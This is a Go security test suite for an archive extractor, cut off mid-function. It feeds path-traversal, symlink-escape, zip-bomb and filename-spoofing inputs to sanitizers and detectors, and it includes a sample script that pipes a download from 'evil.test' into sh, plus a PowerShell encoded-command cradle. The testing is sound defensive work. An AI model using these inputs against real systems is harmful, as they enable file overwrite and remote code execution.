// SPDX-License-Identifier: MIT AND LicenseRef-MITNC-1.0
// Copyright (c) 2026 scriptk1d

package security

import (
	"bytes"
	"context"
	"errors"
	"io/fs"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"

	"github.com/scriptk1d/packvector/pkg/vfs"
)

// TestSanitizeRelPathBlocksKnownPathVulnerabilities covers ZipSlip, absolute/UNC/drive paths,
// NTFS Alternate Data Streams, Windows reserved DOS device names, trailing-dot/space spoofing,
// NUL/control characters, Unicode BiDi RLO spoofing, and excessive depth/length DoS.
func TestSanitizeRelPathBlocksKnownPathVulnerabilities(t *testing.T) {
	malicious := []struct {
		name string
		raw  string
	}{
		// 1. Classic ZipSlip & mixed-separator traversal (CVE-2018-1002200)
		{"zipslip_parent", "../evil.txt"},
		{"zipslip_deep_parent", "../../../../etc/passwd"},
		{"zipslip_mid_dotdot", "safe/sub/../../../evil.txt"},
		{"zipslip_trailing_dotdot", "safe/sub/.."},
		{"zipslip_dotdot_only", ".."},
		{"zipslip_backslash", `..\evil.txt`},
		{"zipslip_backslash_deep", `a\b\..\..\..\evil.txt`},
		{"zipslip_mixed_sep", `a/b\..\..\../evil.txt`},
		{"zipslip_dotslash_parent", "./../evil.txt"},

		// 2. Absolute paths, UNC network shares, and Windows extended device paths
		{"abs_unix", "/etc/passwd"},
		{"abs_unix_double_slash", "//etc/shadow"},
		{"abs_unc_forward", "//attacker-server/share/payload.dll"},
		{"abs_unc_backslash", `\\attacker-server\share\payload.dll`},
		{"abs_win_root_backslash", `\Windows\System32\evil.dll`},
		{"abs_win_extended_prefix", `\\?\C:\Windows\System32\evil.dll`},
		{"abs_win_device_namespace", `\\.\PhysicalDrive0`},

		// 3. Drive-letter prefixed & drive-relative paths
		{"drive_abs_backslash", `C:\Users\Public\evil.exe`},
		{"drive_abs_forward", "C:/Windows/win.ini"},
		{"drive_relative_no_slash", "C:relative_escape.txt"},
		{"drive_lowercase", "d:secret.dat"},

		// 4. NTFS Alternate Data Streams (ADS) & colon injection
		{"ntfs_ads_zone", "readme.txt:Zone.Identifier"},
		{"ntfs_ads_data", "doc.pdf:evil.exe:$DATA"},
		{"ntfs_ads_nested", "sub/file.txt:hidden"},
		{"ntfs_ads_leading_colon", ":hidden_stream"},

		// 5. Windows reserved DOS device names (with and without extensions/subfolders)
		{"dos_con", "CON"},
		{"dos_prn_lower", "prn"},
		{"dos_aux_ext", "AUX.txt"},
		{"dos_nul_nested", "dir/sub/nul.log"},
		{"dos_com1", "COM1"},
		{"dos_com9_compound", "dir/com9.tar.gz"},
		{"dos_lpt1", "LPT1.bin"},
		{"dos_lpt9_space", "dir/LPT9 .txt"},

		// 6. Windows trailing dot / trailing space filename & extension spoofing (CVE-2023-38831 style)
		{"trailing_dot_file", "invoice.pdf."},
		{"trailing_dots_multi", "script.bat..."},
		{"trailing_space_file", "readme.txt "},
		{"trailing_dot_dir", "folder./payload.txt"},
		{"trailing_space_dir", "folder /payload.txt"},

		// 7. NUL byte & ASCII control character injection
		{"nul_extension_trunc", "safe.txt\x00.exe"},
		{"nul_middle_dir", "dir\x00/file.txt"},
		{"ctrl_newline", "line1\nline2.txt"},
		{"ctrl_carriage_return", "fake.txt\r.sh"},
		{"ctrl_tab", "col1\tcol2.txt"},
		{"ctrl_del", "bad\x7fname.txt"},

		// 8. Unicode BiDi override / isolate spoofing (RLO Trojan Source)
		{"bidi_rlo_spoof", "invoice_\u202egnp.exe"},
		{"bidi_lro_spoof", "dir/\u202dreport.pdf"},
		{"bidi_rli_spoof", "file_\u2067txt.scr"},

		// 9. Path depth & path length DoS
		{"excessive_depth_150", strings.Repeat("a/", 150) + "leaf.txt"},
		{"excessive_length_5000", strings.Repeat("x", 5000) + ".txt"},
	}

	for _, tc := range malicious {
		t.Run(tc.name, func(t *testing.T) {
			got, err := SanitizeRelPath(tc.raw)
			if err == nil {
				t.Fatalf("expected SanitizeRelPath(%q) to FAIL, but succeeded with %q", tc.raw, got)
			}
			if !errors.Is(err, ErrPathTraversal) {
				t.Fatalf("expected ErrPathTraversal for %q, got %v", tc.raw, err)
			}
		})
	}
}

func TestSanitizeRelPathAllowsValidPaths(t *testing.T) {
	valid := []struct {
		raw  string
		want string
	}{
		{"readme.md", "readme.md"},
		{"src/pkg/main.go", "src/pkg/main.go"},
		{`src\pkg\main.go`, "src/pkg/main.go"},
		{"./src/./main.go", "src/main.go"},
		{".gitignore", ".gitignore"},
		{".github/workflows/ci.yml", ".github/workflows/ci.yml"},
		{"archive.tar.zst", "archive.tar.zst"},
		{"console/printer/auxiliary.txt", "console/printer/auxiliary.txt"}, // prefixes of CON/PRN/AUX are valid
		{"dir/file with spaces.txt", "dir/file with spaces.txt"},
		{".", ""},
		{"", ""},
	}
	for _, tc := range valid {
		got, err := SanitizeRelPath(tc.raw)
		if err != nil {
			t.Fatalf("SanitizeRelPath(%q) unexpectedly failed: %v", tc.raw, err)
		}
		if got != tc.want {
			t.Fatalf("SanitizeRelPath(%q) = %q, want %q", tc.raw, got, tc.want)
		}
	}
}

// TestValidateLinkTargetBlocksSymlinkAndHardlinkEscapes covers absolute symlinks/hardlinks,
// relative over-traversal symlinks, backslash escapes, Windows drive/ADS targets, BiDi/NUL targets,
// and reserved device link targets.
func TestValidateLinkTargetBlocksSymlinkAndHardlinkEscapes(t *testing.T) {
	cases := []struct {
		name       string
		entryPath  string
		target     string
		isHardlink bool
	}{
		{"symlink_abs_unix", "link", "/etc/passwd", false},
		{"symlink_abs_unc", "link", `\\server\share\file`, false},
		{"symlink_abs_drive", "link", `C:\Windows\win.ini`, false},
		{"symlink_ads_target", "link", "file.txt:Zone.Identifier", false},
		{"symlink_rel_escape_root", "link", "../outside.txt", false},
		{"symlink_rel_escape_nested", "a/b/link", "../../../outside.txt", false},
		{"symlink_backslash_escape", "a/link", `..\..\outside.txt`, false},
		{"symlink_nul_target", "link", "safe.txt\x00/../../etc/passwd", false},
		{"symlink_bidi_target", "link", "doc_\u202efdp.exe", false},
		{"symlink_empty_target", "link", "", false},
		{"symlink_reserved_dos", "link", "dir/CON.txt", false},

		{"hardlink_abs_unix", "hl", "/etc/passwd", true},
		{"hardlink_abs_backslash", "hl", `\etc\shadow`, true},
		{"hardlink_rel_escape", "a/hl", "../outside.txt", true},
		{"hardlink_drive", "hl", `C:\boot.ini`, true},
		{"hardlink_ads", "hl", "safe.txt:stream", true},
		{"hardlink_nul", "hl", "a\x00b", true},
		{"hardlink_empty", "hl", "", true},
		{"hardlink_reserved_dos", "hl", "NUL", true},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got, err := ValidateLinkTarget(tc.entryPath, tc.target, tc.isHardlink)
			if err == nil {
				t.Fatalf("ValidateLinkTarget(%q, %q, hard=%v) unexpectedly succeeded with %q",
					tc.entryPath, tc.target, tc.isHardlink, got)
			}
			if !errors.Is(err, ErrSymlinkEscape) {
				t.Fatalf("expected ErrSymlinkEscape, got %v", err)
			}
		})
	}

	// Verify safe in-root relative symlink & hardlink remain allowed.
	if _, err := ValidateLinkTarget("sub/latest", "../v1/app.bin", false); err != nil {
		t.Fatalf("expected valid internal relative symlink to pass, got %v", err)
	}
	if _, err := ValidateLinkTarget("sub/copy.bin", "v1/app.bin", true); err != nil {
		t.Fatalf("expected valid internal hardlink to pass, got %v", err)
	}
}

// TestRootWriterBlocksRawNameDivergenceAndEscapes verifies that even if a format driver stripped
// leading slashes from entry.Path, RootWriter still rejects malicious entry.RawName.
func TestRootWriterBlocksRawNameDivergenceAndEscapes(t *testing.T) {
	dest := t.TempDir()
	rw, err := NewRootWriter(dest, RootWriterOptions{StrictThreats: true, FastOverwrite: true})
	if err != nil {
		t.Fatal(err)
	}
	defer rw.Finalize(context.Background())

	divergentEntries := []vfs.Entry{
		{Path: "etc/passwd", RawName: []byte("/etc/passwd"), Mode: 0o644},
		{Path: "evil.txt", RawName: []byte("../evil.txt"), Mode: 0o644},
		{Path: "win.ini", RawName: []byte(`C:\Windows\win.ini`), Mode: 0o644},
		{Path: "stream.txt", RawName: []byte("stream.txt:evil"), Mode: 0o644},
		{Path: "nul.txt", RawName: []byte("safe.txt\x00.exe"), Mode: 0o644},
	}

	ctx := context.Background()
	for _, e := range divergentEntries {
		err := rw.ConsumeEntry(ctx, &e, bytes.NewReader([]byte("pwned")))
		if !errors.Is(err, ErrPathTraversal) {
			t.Fatalf("expected ErrPathTraversal for RawName=%q Path=%q, got %v", string(e.RawName), e.Path, err)
		}
		errBuf := rw.ConsumeBufferedEntry(ctx, &e, []byte("pwned"))
		if !errors.Is(errBuf, ErrPathTraversal) {
			t.Fatalf("expected ErrPathTraversal in ConsumeBufferedEntry for RawName=%q, got %v", string(e.RawName), errBuf)
		}
	}
}

// TestRootWriterBlocksPreExistingSymlinkOutsideRoot proves os.OpenRoot kernel confinement stops
// writing through a pre-existing symlink inside destDir that points to an external directory.
func TestRootWriterBlocksPreExistingSymlinkOutsideRoot(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("symlink creation requires elevated privilege on default Windows runners")
	}
	outside := t.TempDir()
	dest := t.TempDir()

	// Pre-plant a symlink inside dest pointing outside the extraction root!
	if err := os.Symlink(outside, filepath.Join(dest, "escape_dir")); err != nil {
		t.Fatalf("setup symlink: %v", err)
	}

	rw, err := NewRootWriter(dest, RootWriterOptions{StrictThreats: true, FastOverwrite: true})
	if err != nil {
		t.Fatal(err)
	}
	ctx := context.Background()
	entry := vfs.Entry{
		Path:             "escape_dir/pwned.txt",
		RawName:          []byte("escape_dir/pwned.txt"),
		Mode:             0o644,
		UncompressedSize: 5,
	}
	writeErr := rw.ConsumeEntry(ctx, &entry, bytes.NewReader([]byte("pwned")))
	_ = rw.Finalize(ctx)

	if writeErr == nil {
		t.Fatalf("expected os.OpenRoot to block write through pre-existing external symlink!")
	}
	if _, statErr := os.Stat(filepath.Join(outside, "pwned.txt")); statErr == nil {
		t.Fatalf("CRITICAL: file escaped into outside directory %s!", outside)
	}
}

// TestRootWriterBlocksHardlinkToSymlinkAndSymlinkOverDir verifies that hardlinks cannot point to
// symlinks or missing files, and symlinks cannot clobber extracted directories.
func TestRootWriterBlocksHardlinkToSymlinkAndSymlinkOverDir(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("symlink creation requires elevated privilege on default Windows runners")
	}
	dest := t.TempDir()
	rw, err := NewRootWriter(dest, RootWriterOptions{StrictThreats: false, FastOverwrite: true})
	if err != nil {
		t.Fatal(err)
	}
	ctx := context.Background()

	// 1. Extract a legitimate file inside sub/
	_ = rw.ConsumeEntry(ctx, &vfs.Entry{Path: "sub/real.txt", Mode: 0o644, UncompressedSize: 4}, bytes.NewReader([]byte("good")))
	// 2. Archive tries to create symlink "sym -> sub/real.txt" AND hardlink "hl_to_sym -> sym"
	_ = rw.ConsumeEntry(ctx, &vfs.Entry{Path: "sym", Mode: fs.ModeSymlink | 0o777, LinkTarget: "sub/real.txt"}, nil)
	_ = rw.ConsumeEntry(ctx, &vfs.Entry{Path: "hl_to_sym", Mode: 0o644, LinkTarget: "sym"}, nil)
	// 3. Archive tries to replace existing directory "sub" with a symlink
	_ = rw.ConsumeEntry(ctx, &vfs.Entry{Path: "sub", Mode: fs.ModeSymlink | 0o777, LinkTarget: "sym"}, nil)

	if err := rw.Finalize(ctx); err != nil {
		t.Fatalf("Finalize non-strict should skip threats cleanly, got %v", err)
	}
	if _, err := os.Lstat(filepath.Join(dest, "hl_to_sym")); err == nil {
		t.Fatalf("hardlink to symlink should have been blocked")
	}
	subInfo, err := os.Lstat(filepath.Join(dest, "sub"))
	if err != nil || !subInfo.IsDir() {
		t.Fatalf("directory sub should not be clobbered by symlink: info=%v err=%v", subInfo, err)
	}
	if rw.SkippedThreats() < 2 {
		t.Fatalf("expected >= 2 skipped link threats, got %d", rw.SkippedThreats())
	}
}

// TestRootWriterBlocksDecompressionBombs verifies both expansion-ratio bomb protection
// (ErrBombRatio) and total extracted byte quota protection (ErrBombQuota).
func TestRootWriterBlocksDecompressionBombs(t *testing.T) {
	ctx := context.Background()

	// 1. Total byte quota bomb (quota = 128 KiB, entry emits 512 KiB)
	t.Run("quota_bomb", func(t *testing.T) {
		dest := t.TempDir()
		rw, err := NewRootWriter(dest, RootWriterOptions{
			MaxTotalBytes: 128 << 10,
			MaxBombRatio:  200,
			FastOverwrite: true,
		})
		if err != nil {
			t.Fatal(err)
		}
		payload := make([]byte, 512<<10)
		err = rw.ConsumeEntry(ctx, &vfs.Entry{
			Path:             "huge.bin",
			Mode:             0o644,
			UncompressedSize: int64(len(payload)),
			CompressedSize:   int64(len(payload)),
		}, bytes.NewReader(payload))
		_ = rw.Finalize(ctx)

		if !errors.Is(err, ErrBombQuota) {
			t.Fatalf("expected ErrBombQuota, got %v", err)
		}
		if _, statErr := os.Stat(filepath.Join(dest, "huge.bin")); statErr == nil {
			t.Fatalf("partial bomb file must be removed on quota abort")
		}
	})

	// 2. Expansion ratio bomb (>16 MiB grace, 20 MiB payload claiming 10 KiB compressed = 2048x > 200x)
	t.Run("ratio_bomb", func(t *testing.T) {
		dest := t.TempDir()
		rw, err := NewRootWriter(dest, RootWriterOptions{
			MaxTotalBytes: 1 << 30,
			MaxBombRatio:  200,
			FastOverwrite: true,
		})
		if err != nil {
			t.Fatal(err)
		}
		payload := make([]byte, 20<<20)
		err = rw.ConsumeEntry(ctx, &vfs.Entry{
			Path:             "zbsm.bin",
			Mode:             0o644,
			UncompressedSize: int64(len(payload)),
			CompressedSize:   10 << 10,
		}, bytes.NewReader(payload))
		_ = rw.Finalize(ctx)

		if !errors.Is(err, ErrBombRatio) {
			t.Fatalf("expected ErrBombRatio, got %v", err)
		}
		if _, statErr := os.Stat(filepath.Join(dest, "zbsm.bin")); statErr == nil {
			t.Fatalf("partial ratio-bomb file must be removed on abort")
		}
	})
}

// TestRootWriterStripsPrivilegedBitsDevicesAndUnsafeXattrs verifies setuid/setgid/sticky stripping,
// rejection of device/FIFO/socket special nodes, and blocking of privileged xattrs.
func TestRootWriterStripsPrivilegedBitsDevicesAndUnsafeXattrs(t *testing.T) {
	dest := t.TempDir()
	rw, err := NewRootWriter(dest, RootWriterOptions{FastOverwrite: true})
	if err != nil {
		t.Fatal(err)
	}
	ctx := context.Background()

	// Setuid + Setgid + Sticky regular file with privileged xattrs
	suidEntry := vfs.Entry{
		Path:             "bin/tool",
		Mode:             fs.ModeSetuid | fs.ModeSetgid | fs.ModeSticky | 0o755,
		UncompressedSize: 4,
		Xattrs: map[string][]byte{
			"security.capability":     {0x01, 0x02},
			"system.posix_acl_access": {0x03, 0x04},
			"trusted.overlay.opaque":  []byte("y"),
			"com.apple.quarantine":    []byte("0081;0;evil;"),
			"user.packvector.safe":    []byte("ok"),
		},
	}
	if err := rw.ConsumeEntry(ctx, &suidEntry, bytes.NewReader([]byte("elf!"))); err != nil {
		t.Fatalf("ConsumeEntry suid: %v", err)
	}

	// Special nodes: char device, block device, FIFO, Unix socket -> must NEVER be created!
	specials := []vfs.Entry{
		{Path: "dev/null", Mode: fs.ModeDevice | fs.ModeCharDevice | 0o666},
		{Path: "dev/sda", Mode: fs.ModeDevice | 0o660},
		{Path: "run/pipe", Mode: fs.ModeNamedPipe | 0o644},
		{Path: "run/sock", Mode: fs.ModeSocket | 0o755},
	}
	for i := range specials {
		if err := rw.ConsumeEntry(ctx, &specials[i], nil); err != nil {
			t.Fatalf("special node %s errored: %v", specials[i].Path, err)
		}
	}

	if err := rw.Finalize(ctx); err != nil {
		t.Fatalf("Finalize: %v", err)
	}

	st, err := os.Lstat(filepath.Join(dest, "bin", "tool"))
	if err != nil {
		t.Fatalf("stat bin/tool: %v", err)
	}
	if st.Mode()&(fs.ModeSetuid|fs.ModeSetgid|fs.ModeSticky) != 0 {
		t.Fatalf("privileged mode bits were NOT stripped: %v", st.Mode())
	}

	for _, sp := range specials {
		if _, err := os.Lstat(filepath.Join(dest, filepath.FromSlash(sp.Path))); err == nil {
			t.Fatalf("special device/pipe/socket node %s must NEVER be created on disk!", sp.Path)
		}
	}
}

// TestSmartRootSubdirSanitizesMaliciousArchiveNames ensures crafted archive filenames
// (like "../../evil.zip" or "CON.tar.gz") cannot escape baseDestDir during SmartRoot wrapping.
func TestSmartRootSubdirSanitizesMaliciousArchiveNames(t *testing.T) {
	base := t.TempDir()
	maliciousNames := []string{
		"../../evil.zip",
		"CON.tar.gz",
		"NUL.zip",
		"/etc/shadow.tar.zst",
		"foo:bar.zip",
		"doc.\u202e.zip",
	}
	for _, name := range maliciousNames {
		got := ChooseSmartRootSubdir(base, name)
		rel, err := filepath.Rel(base, got)
		if err != nil || strings.HasPrefix(rel, "..") || filepath.IsAbs(rel) {
			t.Fatalf("ChooseSmartRootSubdir(%q, %q) escaped base: got %q (rel=%q)", base, name, got, rel)
		}
	}
}

// TestConflictPoliciesPreventSilentOverwrite verifies ConflictSkip, ConflictAutoRename, and ConflictAbort.
func TestConflictPoliciesPreventSilentOverwrite(t *testing.T) {
	ctx := context.Background()

	t.Run("skip", func(t *testing.T) {
		dest := t.TempDir()
		orig := filepath.Join(dest, "config.json")
		_ = os.WriteFile(orig, []byte("PROTECTED"), 0o644)

		rw, err := NewRootWriter(dest, RootWriterOptions{
			FastOverwrite: false,
			OnConflict:    func(context.Context, string) (ConflictAction, error) { return ConflictSkip, nil },
		})
		if err != nil {
			t.Fatal(err)
		}
		_ = rw.ConsumeEntry(ctx, &vfs.Entry{Path: "config.json", Mode: 0o644, UncompressedSize: 7}, bytes.NewReader([]byte("EVIL!!!")))
		_ = rw.Finalize(ctx)

		got, _ := os.ReadFile(orig)
		if string(got) != "PROTECTED" {
			t.Fatalf("ConflictSkip failed: file was overwritten with %q", string(got))
		}
	})

	t.Run("autorename", func(t *testing.T) {
		dest := t.TempDir()
		orig := filepath.Join(dest, "config.json")
		_ = os.WriteFile(orig, []byte("ORIGINAL"), 0o644)

		rw, err := NewRootWriter(dest, RootWriterOptions{
			FastOverwrite: false,
			OnConflict:    func(context.Context, string) (ConflictAction, error) { return ConflictAutoRename, nil },
		})
		if err != nil {
			t.Fatal(err)
		}
		_ = rw.ConsumeEntry(ctx, &vfs.Entry{Path: "config.json", Mode: 0o644, UncompressedSize: 3}, bytes.NewReader([]byte("NEW")))
		_ = rw.Finalize(ctx)

		gotOrig, _ := os.ReadFile(orig)
		gotRenamed, err := os.ReadFile(filepath.Join(dest, "config (1).json"))
		if string(gotOrig) != "ORIGINAL" || err != nil || string(gotRenamed) != "NEW" {
			t.Fatalf("ConflictAutoRename failed: orig=%q renamed=%q err=%v", string(gotOrig), string(gotRenamed), err)
		}
	})

	t.Run("abort", func(t *testing.T) {
		dest := t.TempDir()
		_ = os.WriteFile(filepath.Join(dest, "config.json"), []byte("ORIGINAL"), 0o644)

		rw, err := NewRootWriter(dest, RootWriterOptions{
			FastOverwrite: false,
			OnConflict:    func(context.Context, string) (ConflictAction, error) { return ConflictAbort, nil },
		})
		if err != nil {
			t.Fatal(err)
		}
		cErr := rw.ConsumeEntry(ctx, &vfs.Entry{Path: "config.json", Mode: 0o644, UncompressedSize: 3}, bytes.NewReader([]byte("NEW")))
		_ = rw.Finalize(ctx)
		if !errors.Is(cErr, context.Canceled) {
			t.Fatalf("expected context.Canceled on ConflictAbort, got %v", cErr)
		}
	})
}

// TestYAMLRuleEngineDetectsCommonArchiveMalwarePatterns verifies metadata + payload detection
// across double extensions, executable masquerading, persistence paths, and script cradles.
func TestYAMLRuleEngineDetectsCommonArchiveMalwarePatterns(t *testing.T) {
	eng := DefaultRuleEngine()

	entries := []vfs.Entry{
		{ID: 0, Path: "../traversal.sh", RawName: []byte("../traversal.sh"), Mode: 0o644},
		{ID: 1, Path: "invoice.pdf.exe", RawName: []byte("invoice.pdf.exe"), Mode: 0o644},
		{ID: 2, Path: ".ssh/authorized_keys", RawName: []byte(".ssh/authorized_keys"), Mode: 0o644},
		{ID: 3, Path: "escape_link", RawName: []byte("escape_link"), Mode: fs.ModeSymlink | 0o777, LinkTarget: "/etc/passwd"},
		{ID: 4, Path: "suid_helper", RawName: []byte("suid_helper"), Mode: fs.ModeSetuid | 0o755},
		{ID: 5, Path: "bomb.dat", RawName: []byte("bomb.dat"), Mode: 0o644, CompressedSize: 1024, UncompressedSize: 50 << 20},
	}

	rep := ScanEntriesWithEngine(entries, 200, eng)
	if rep.Level != RiskBlocked {
		t.Fatalf("expected RiskBlocked posture, got %s", rep.Level)
	}
	if rep.TraversalCount != 1 || rep.LinkEscapeCount != 1 || rep.SetuidModeCount != 1 || rep.BombSuspectCount != 1 {
		t.Fatalf("unexpected static threat counts: %+v", rep)
	}
	if rep.RuleHitCount < 1 {
		t.Fatalf("expected built-in YAML metadata rules to match double-extension / persistence entries")
	}

	// Payload rules: PE header disguised inside .jpg + PowerShell encoded command + PHP webshell
	peDisguised := vfs.Entry{ID: 10, Path: "photo.jpg", Mode: 0o644}
	peHits := eng.MatchPayload(&peDisguised, []byte("MZ\x90\x00\x03\x00\x00\x00PE_HEADER_FAKE"), 3.2)
	if len(peHits) == 0 {
		t.Fatalf("expected PE-in-image masquerading YAML rule to fire")
	}

	psScript := vfs.Entry{ID: 11, Path: "update.ps1", Mode: 0o644}
	psHits := eng.MatchPayload(&psScript, []byte("PoWeRsHeLl -NoP -W Hidden -EncodedCommand SQBFAFgA"), 4.1)
	if len(psHits) == 0 {
		t.Fatalf("expected case-insensitive SIMD PowerShell cradle YAML rule to fire")
	}
}

// TestValidateSymlinkChainDefeatsCVE2025_4517AndCycles verifies multi-step chained symlink
// escape detection (CVE-2025-4517 / CVE-2025-11001), case-folded chains, and symlink cycle detection.
func TestValidateSymlinkChainDefeatsCVE2025_4517AndCycles(t *testing.T) {
	// Classic CVE-2025-4517 / CVE-2025-11001 two-stage symlink escape:
	// Stage 1: a/b/link1 -> ../.. (resolves to extraction root ".", individually valid)
	// Stage 2: escape -> a/b/link1/../../etc/passwd (lexically cleans to "a/etc/passwd",
	//          but following link1 jumps to "." and then climbs out to "../../etc/passwd"!)
	cveMap := map[string]string{
		"a/b/link1": "../..",
		"escape":    "a/b/link1/../../etc/passwd",
		"case_esc":  "A/B/LINK1/../../etc/passwd",
	}
	if _, err := ValidateSymlinkChain("escape", cveMap["escape"], cveMap); !errors.Is(err, ErrSymlinkEscape) {
		t.Fatalf("expected chained symlink escape to be blocked with ErrSymlinkEscape, got %v", err)
	}
	if _, err := ValidateSymlinkChain("case_esc", cveMap["case_esc"], cveMap); !errors.Is(err, ErrSymlinkEscape) {
		t.Fatalf("expected case-folded chained symlink escape to be blocked, got %v", err)
	}

	// Cyclic symlink loop detection (loopA <-> loopB and self-loop)
	cycleMap := map[string]string{
		"loopA": "loopB",
		"loopB": "loopA",
		"self":  "self",
	}
	if _, err := ValidateSymlinkChain("loopA", "loopB", cycleMap); !errors.Is(err, ErrSymlinkEscape) {
		t.Fatalf("expected cyclic symlink loopA<->loopB to be blocked, got %v", err)
	}
	if _, err := ValidateSymlinkChain("self", "self", cycleMap); !errors.Is(err, ErrSymlinkEscape) {
		t.Fatalf("expected self-loop symlink to be blocked, got %v", err)
	}

	// Safe multi-hop internal symlink chain stays allowed!
	safeMap := map[string]string{
		"a/b/hop1": "../hop2",
		"a/hop2":   "real.txt",
	}
	resolved, err := ValidateSymlinkChain("a/b/hop1", "../hop2", safeMap)
	if err != nil || resolved != "a/real.txt" {
		t.Fatalf("expected valid internal chain to resolve to a/real.txt, got %q err=%v", resolved, err)
	}

	// End-to-end RootWriter verification of chained symlink escape blocking
	if runtime.GOOS != "windows" {
		dest := t.TempDir()
		rw, err := NewRootWriter(dest, RootWriterOptions{StrictThreats: false, FastOverwrite: true})
		if err != nil {
			t.Fatal(err)
		}
		ctx := context.Background()
		_ = rw.ConsumeEntry(ctx, &vfs.Entry{Path: "a/b/link1", Mode: fs.ModeSymlink | 0o777, LinkTarget: "../.."}, nil)
		_ = rw.ConsumeEntry(ctx, &vfs.Entry{Path: "escape", Mode: fs.ModeSymlink | 0o777, LinkTarget: "a/b/link1/../../etc/passwd"}, nil)
		_ = rw.ConsumeEntry(ctx, &vfs.Entry{Path: "loopA", Mode: fs.ModeSymlink | 0o777, LinkTarget: "loopB"}, nil)
		_ = rw.ConsumeEntry(ctx, &vfs.Entry{Path: "loopB", Mode: fs.ModeSymlink | 0o777, LinkTarget: "loopA"}, nil)
		if err := rw.Finalize(ctx); err != nil {
			t.Fatalf("Finalize non-strict: %v", err)
		}
		for _, blocked := range []string{"escape", "loopA", "loopB"} {
			if _, statErr := os.Lstat(filepath.Join(dest, blocked)); statErr == nil {
				t.Fatalf("chained/cyclic symlink %q should NOT have been materialized on disk!", blocked)
			}
		}
	}
}

func TestScanEntriesDetectsChainedSymlinkEscapeAndCycle(t *testing.T) {
	entries := []vfs.Entry{
		{ID: 0, Path: "a/b/link1", RawName: []byte("a/b/link1"), Mode: fs.ModeSymlink | 0o777, LinkTarget: "../.."},
		{ID: 1, Path: "escape", RawName: []byte("escape"), Mode: fs.ModeSymlink | 0o777, LinkTarget: "a/b/link1/../../etc/passwd"},
		{ID: 2, Path: "loopA", RawName: []byte("loopA"), Mode: fs.ModeSymlink | 0o777, LinkTarget: "loopB"},
		{ID: 3, Path: "loopB", RawName: []byte("loopB"), Mode: fs.ModeSymlink | 0o777, LinkTarget: "loopA"},
	}
	rep := ScanEntries(entries, 200)
	if rep.Level != RiskBlocked {
		t.Fatalf("expected RiskBlocked for chained symlink escape, got %s", rep.Level)
	}
	var chainHits int
	for _, iss := range rep.Issues {
		if iss.RuleID == "PV-CORE-LINKCHAIN" {
			chainHits++
		}
	}
	if chainHits < 3 {
		t.Fatalf("expected >= 3 PV-CORE-LINKCHAIN findings, got %d (%+v)", chainHits, rep.Issues)
	}
}

func TestDetectExtensionSpoofingCatchesDisguisedExecutables(t *testing.T) {
	// Valid Windows PE header disguised as invoice.pdf
	pe := make([]byte, 128)
	pe[0], pe[1] = 'M', 'Z'
	pe[60] = 0x40
	copy(pe[64:68], "PE\x00\x00")
	if iss, ok := DetectExtensionSpoofing(&vfs.Entry{Path: "invoice.pdf"}, pe); !ok || iss.RuleID != "PV-CORE-SPOOF-PE" {
		t.Fatalf("expected PV-CORE-SPOOF-PE for disguised PE, got ok=%v iss=%+v", ok, iss)
	}

	// Legitimate .exe must NOT be flagged as spoofed
	if _, ok := DetectExtensionSpoofing(&vfs.Entry{Path: "setup.exe"}, pe); ok {
		t.Fatalf("legitimate .exe should not trigger extension spoofing")
	}

	// Plain text starting with "MZ " must NOT false-positive as PE
	if _, ok := DetectExtensionSpoofing(&vfs.Entry{Path: "notes.txt"}, []byte("MZ is a common abbreviation in plain text notes...")); ok {
		t.Fatalf("plain text starting with MZ should not false-positive as PE")
	}

	// ELF disguised as photo.jpg
	if iss, ok := DetectExtensionSpoofing(&vfs.Entry{Path: "photo.jpg"}, []byte("\x7fELF\x02\x01\x01\x00")); !ok || iss.RuleID != "PV-CORE-SPOOF-ELF" {
		t.Fatalf("expected PV-CORE-SPOOF-ELF, got ok=%v iss=%+v", ok, iss)
	}

	// Mach-O disguised as report.docx
	if iss, ok := DetectExtensionSpoofing(&vfs.Entry{Path: "report.docx"}, []byte{0xcf, 0xfa, 0xed, 0xfe, 0x07, 0x00, 0x00, 0x01}); !ok || iss.RuleID != "PV-CORE-SPOOF-MACHO" {
		t.Fatalf("expected PV-CORE-SPOOF-MACHO, got ok=%v iss=%+v", ok, iss)
	}

	// Shebang script disguised as resume.pdf
	if iss, ok := DetectExtensionSpoofing(&vfs.Entry{Path: "resume.pdf"}, []byte("#!/bin/sh\ncurl http://evil.test | sh\n")); !ok || iss.RuleID != "PV-CORE-SPOOF-SCRIPT" {
		t.Fatalf("expected PV-CORE-SPOOF-SCRIPT, got ok=%v iss=%+v", ok, iss)
	}
}

func TestScanEntriesDetectsOverlappingExtentBombAndDecodedBiDi(t *testing.T) {
	// 1. Overlapping-extent ZIP bomb (zbsm / CVE-2019-13232): 20 entries sharing exact physical extent
	var bombEntries []vfs.Entry
	for i := range 20 {
		name := "file" + string(rune('a'+i)) + ".bin"
		bombEntries = append(bombEntries, vfs.Entry{
			ID:               vfs.EntryID(i),
			StreamID:         -1,
			RawName:          []byte(name),
			Path:             name,
			PhysicalOffset:   128,
			CompressedSize:   1024,
			UncompressedSize: 4 << 20, // <16 MiB per-entry grace!
			Mode:             0o644,
		})
	}
	rep := ScanEntries(bombEntries, 200)
	if rep.Level != RiskBlocked {
		t.Fatalf("expected RiskBlocked for overlapping-extent bomb, got %s", rep.Level)
	}
	foundOverlap := false
	for _, iss := range rep.Issues {
		if iss.RuleID == "PV-CORE-OVERLAP-BOMB" {
			foundOverlap = true
			break
		}
	}
	if !foundOverlap {
		t.Fatalf("expected PV-CORE-OVERLAP-BOMB issue, got %+v", rep.Issues)
	}

	// 2. Decoded Path BiDi RLO must be caught even if RawName did not decode as U+202E UTF-8
	bidiEntries := []vfs.Entry{
		{
			ID:      0,
			RawName: []byte("invoice_raw.pdf"),
			Path:    "invoice_\u202efdp.exe",
			Mode:    0o644,
		},
	}
	bidiRep := ScanEntries(bidiEntries, 200)
	if bidiRep.Level != RiskBlocked || bidiRep.TraversalCount == 0 {
		t.Fatalf("expected RiskBlocked + traversal catch on decoded BiDi RLO Path, got %+v", bidiRep)
	}
}

func TestRootWriterRichConflictPoliciesAndZeroCRCDetection(t *testing.T) {
	dest := t.TempDir()
	existingPath := filepath.Join(dest, "report.pdf")
	newerTime := time.Date(2026, 6, 1, 12, 0, 0, 0, time.UTC)
	olderTime := time.Date(2025, 1, 1, 12, 0, 0, 0, time.UTC)
	if err := os.WriteFile(existingPath, []byte("existing-disk"), 0o644); err != nil {
